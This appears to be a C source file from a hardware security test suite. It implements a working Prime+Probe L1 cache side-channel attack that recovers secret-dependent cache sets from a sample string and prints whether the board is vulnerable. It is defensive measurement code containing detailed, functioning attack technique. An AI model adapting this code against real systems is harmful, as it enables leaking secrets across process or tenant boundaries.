/**
 * sca-prime-probe: cache-occupancy side channel (Prime+Probe), multi-symbol.
 *
 * The attacker primes every cache set with its own congruent lines, the victim
 * architecturally accesses a line mapping to a secret-dependent set (evicting
 * one attacker line), and the attacker probes its own lines to find which set
 * suffered a miss.  No shared line is needed (unlike Flush+Reload): the channel
 * is cache-set occupancy.
 *
 * The L1D conflict stride, associativity and set count come from the runtime
 * cache calibration (sc_calibrate), so the board geometry is not assumed.  The
 * secret's cache set (secret mod sets) is then recovered per byte.
 */
#include "bench.h"

#ifndef SECURITY_ATTACK_ROUNDS
#define SECURITY_ATTACK_ROUNDS 100
#endif
#ifndef SECURITY_SECRET_LEN
#define SECURITY_SECRET_LEN 8
#endif
#define PP_MAX_WAYS 32
#define PP_MAX_SETS 512

static uint8_t pp_buf[1u << 20]
    __attribute__((aligned(SC_EVICT_LINE_MAX_STRIDE)));
static const char secret_str[] = "The Magic Words are Squeamish Ossifrage.";

static uint32_t pp_stride; /* conflict stride (bytes) */
static int pp_ways;        /* associativity */
static int pp_sets;        /* number of sets */

static inline volatile uint8_t *pp_line(int set, int way) {
  return pp_buf + (uintptr_t)set * 64 + (uintptr_t)way * pp_stride;
}

/* A miss is any access that left L1: classify against the calibrated L1/L2
 * midpoint, not a fixed margin above the L1 floor.  On a tight-gap core with
 * variable L1 hit latency a small fixed margin sits inside the L1 hit band and
 * counts genuine hits as misses, flooding the differential histogram with noise. */
static inline int pp_is_miss(uint32_t t, const sc_geom_t *g) {
  return t > (g->t_l1 + g->t_l2) / 2;
}

/* Derive the conflict geometry from the calibrated L1D: the conflict stride is
 * l1_bytes / ways (a VIPT index inside the page offset), and the set count is
 * l1_bytes / (line * ways).  An empirical stride scan is unreliable here because
 * a non-volatile warm load of line 0 is dead-code-eliminated, so the first probe
 * reads cold and reports ways=1 at the smallest candidate stride. */
static int pp_calibrate(const sc_geom_t *g) {
  if (g->l1_ways < 1 || g->l1_stride < SC_LINE_BYTES)
    return -1;
  pp_stride = g->l1_stride;
  pp_ways = (int)g->l1_ways;
  pp_sets = (int)(g->l1_bytes / (SC_LINE_BYTES * g->l1_ways));
  if (pp_sets < 1)
    return -1;
  if (pp_sets > PP_MAX_SETS)
    pp_sets = PP_MAX_SETS;
  if (pp_ways > PP_MAX_WAYS)
    pp_ways = PP_MAX_WAYS;
  return 0;
}

static uint32_t pp_ord[PP_MAX_SETS * PP_MAX_WAYS];
/* Prime in a shuffled (set,way) order: a sequential prime strides by the
 * conflict stride between ways and trains the stride prefetcher to prefetch
 * the primed lines, so a later congruent touch evicts them only intermittently
 * (the prefetcher re-fetches them).  Shuffling denies the prefetcher a stride
 * and makes the victim-set eviction more reliable. */
static void prime_all(void) {
  int n = pp_sets * pp_ways;
  sc_perm_order(pp_ord, (uint32_t)n, 0x51edu);
  for (int k = 0; k < n; k++) {
    int s = (int)(pp_ord[k] / (uint32_t)pp_ways);
    int w = (int)(pp_ord[k] % (uint32_t)pp_ways);
    (void)*pp_line(s, w);
  }
  sc_fence();
}

/* Evict every primed way of one set by touching many further congruent lines.
 * A ways-sized fill evicts the primed ways only probabilistically under
 * pseudo-random (PLRU/NRU/LFSR) replacement, collapsing the victim signal; 64
 * congruent refills drive eviction to ~1 (as in sc_evict_l1_line) so the signal
 * is a full-set miss standing well above the probe's residual self-eviction.
 * The fill count is bounded by the buffer so large-stride geometries stay in
 * range.  All fills map to this one set, so no other primed set is disturbed. */
static void pp_touch_set(int set) {
  uintptr_t base = (uintptr_t)set * SC_LINE_BYTES;
  /* Bit-reversed fill order denies the stride prefetcher a constant stride
   * (a uniform w*stride stream trains it to re-fetch the primed ways, masking
   * the eviction); all fills stay congruent to this one set.  Two fenced passes
   * drive the eviction to ~1 under pseudo-random replacement. */
  for (int pass = 0; pass < 2; pass++) {
    for (int k = 0; k < 64; k++) {
      int r = 0;
      for (int b = 0; b < 6; b++) r = (r << 1) | ((k >> b) & 1);
      int w = pp_ways + r;
      uintptr_t off = base + (uintptr_t)w * pp_stride;
      if (off >= sizeof(pp_buf))
        continue;
      (void)*(volatile uint8_t *)(pp_buf + off);
    }
    sc_fence();
  }
}

/* Probe every way of every set in a shuffled order; count misses per set;
 * return argmax set.  A sequential probe strides by pp_stride between ways and
 * by 64 between sets, training the stride prefetcher to prefetch the next
 * probed line and turn a real eviction miss into a hit; shuffling the (set,way)
 * order denies the prefetcher a constant stride so the eviction is counted. */
static int probe_evicted_set(const sc_geom_t *g, uint32_t *miss_count,
                             uint32_t seed) {
  int n = pp_sets * pp_ways;
  sc_perm_order(pp_ord, (uint32_t)n, seed);
  for (int k = 0; k < n; k++) {
    int s = (int)(pp_ord[k] / (uint32_t)pp_ways);
    int w = (int)(pp_ord[k] % (uint32_t)pp_ways);
    if (pp_is_miss(sc_timed_load(pp_line(s, w)), g))
      miss_count[s]++;
  }
  int best = 0;
  for (int s = 1; s < pp_sets; s++)
    if (miss_count[s] > miss_count[best])
      best = s;
  return best;
}

/* Differential Prime+Probe: the probe's own miss-count writes and stack evict
 * primed ways every round.  Probing the two arms into separate arrays would map
 * those writes to different sets, so the artifact would not cancel; instead both
 * arms probe into the SAME scratch histogram and the null arm touches a fixed
 * reference set half a cache away.  The footprint is then identical, the artifact
 * cancels, and the attack-minus-null difference peaks positively at the victim
 * set and negatively at the reference.  Returns the recovered set and the
 * difference at the expected set. */
static int pp_diff_set(const sc_geom_t *g, int want, uint32_t R,
                       uint32_t *diff_at_want) {
  uint32_t atk[PP_MAX_SETS] = {0}, nul[PP_MAX_SETS] = {0};
  uint32_t mc[PP_MAX_SETS];
  int ref = (want + pp_sets / 2) & (pp_sets - 1);
  for (uint32_t r = 0; r < R; r++) {
    prime_all();
    pp_touch_set(want);
    sc_fence();
    for (int s = 0; s < pp_sets; s++) mc[s] = 0;
    probe_evicted_set(g, mc, 0x9e37u + r);
    for (int s = 0; s < pp_sets; s++) atk[s] += mc[s];
    prime_all();
    pp_touch_set(ref);
    sc_fence();
    for (int s = 0; s < pp_sets; s++) mc[s] = 0;
    probe_evicted_set(g, mc, 0x9e37u + r);
    for (int s = 0; s < pp_sets; s++) nul[s] += mc[s];
  }
  int best = 0;
  int32_t bestd = (int32_t)atk[0] - (int32_t)nul[0];
  for (int s = 1; s < pp_sets; s++) {
    int32_t d = (int32_t)atk[s] - (int32_t)nul[s];
    if (d > bestd) { bestd = d; best = s; }
  }
  int32_t dw = (int32_t)atk[want] - (int32_t)nul[want];
  *diff_at_want = dw > 0 ? (uint32_t)dw : 0;
  return best;
}

int main(void) {
  if (sc_time_selfcheck("sca-prime-probe") != 0)
    return 1;
  sc_geom_t g;
  sc_calibrate(&g);
  if (pp_calibrate(&g) != 0) {
    printf("SCRESULT sca-prime-probe SKIP reason=no-conflict-stride\n");
    printf("[sca-prime-probe] SKIP: could not calibrate L1D geometry\n");
    return 0;
  }
  printf("[sca-prime-probe] geometry: stride=%u ways=%d sets=%d t_l1=%u t_l2=%u\n",
         (unsigned)pp_stride, pp_ways, pp_sets, (unsigned)g.t_l1,
         (unsigned)g.t_l2);
  /* Fault in real private pages: pp_buf is read-only BSS, which Linux backs
   * with the shared zero page, so every congruent "way" would alias to one
   * physical line and the victim could never evict a primed way.  Writing one
   * byte per page breaks the zero-page mapping. */
  for (uint32_t off = 0; off < sizeof(pp_buf); off += SC_PAGE_BYTES)
    ((volatile uint8_t *)pp_buf)[off] = 0;
  sc_fence();
  uint32_t R = SECURITY_ATTACK_ROUNDS;
  int mask = pp_sets - 1;

  /* Positive control: prime, victim accesses a known set, probe finds it via
   * the differential histogram (artifact-cancelled). */
  int want0 = 0x54 & mask;
  uint32_t pos_diff = 0;
  int pos_got = pp_diff_set(&g, want0, R, &pos_diff);
  int pos_ok = (pos_got == want0) && pos_diff >= R / 2;
  printf("[sca-prime-probe] positive control %s (set %d, diff %u/%u)\n",
         pos_ok ? "OK" : "FAIL", pos_got, (unsigned)pos_diff, (unsigned)R);

  int matched = 0;
  printf("[sca-prime-probe] leaking %d cache-set symbols (secret mod %d):\n",
         SECURITY_SECRET_LEN, pp_sets);
  for (int i = 0; i < SECURITY_SECRET_LEN; i++) {
    int want = (uint8_t)secret_str[i] & mask;
    uint32_t diff = 0;
    int got = pp_diff_set(&g, want, R, &diff);
    int ok = (got == want);
    matched += ok;
    printf("  [%2d] want_set=%2d got_set=%2d diff=%u/%u %s\n",
           i, want, got, (unsigned)diff, (unsigned)R, ok ? "OK" : "miss");
  }
  int multibit_ok = pos_ok && matched >= (SECURITY_SECRET_LEN + 1) / 2;
  /* A failed positive control means the channel was not validated, so the
   * verdict is INCONCLUSIVE (no negative claim), matching the other tests. */
  printf("SCRESULT sca-prime-probe %s pos=%d sets=%d rounds=%u\n",
         pos_ok ? "VULNERABLE" : "INCONCLUSIVE", pos_ok, pp_sets,
         (unsigned)R);
  printf("SCRESULT sca-prime-probe-multibit %s pos=%d leaked=%d/%d rounds=%u\n",
         !pos_ok ? "INCONCLUSIVE" : (multibit_ok ? "VULNERABLE" : "NOT_VULNERABLE"),
         pos_ok, matched, SECURITY_SECRET_LEN, (unsigned)R);
  if (multibit_ok)
    printf("[sca-prime-probe] VULNERABLE: Prime+Probe cache-set channel works\n");
  else if (!pos_ok)
    printf("[sca-prime-probe] INCONCLUSIVE: positive control failed\n");
  else
    printf("[sca-prime-probe] NOT VULNERABLE or insufficient signal\n");
  return 0;
}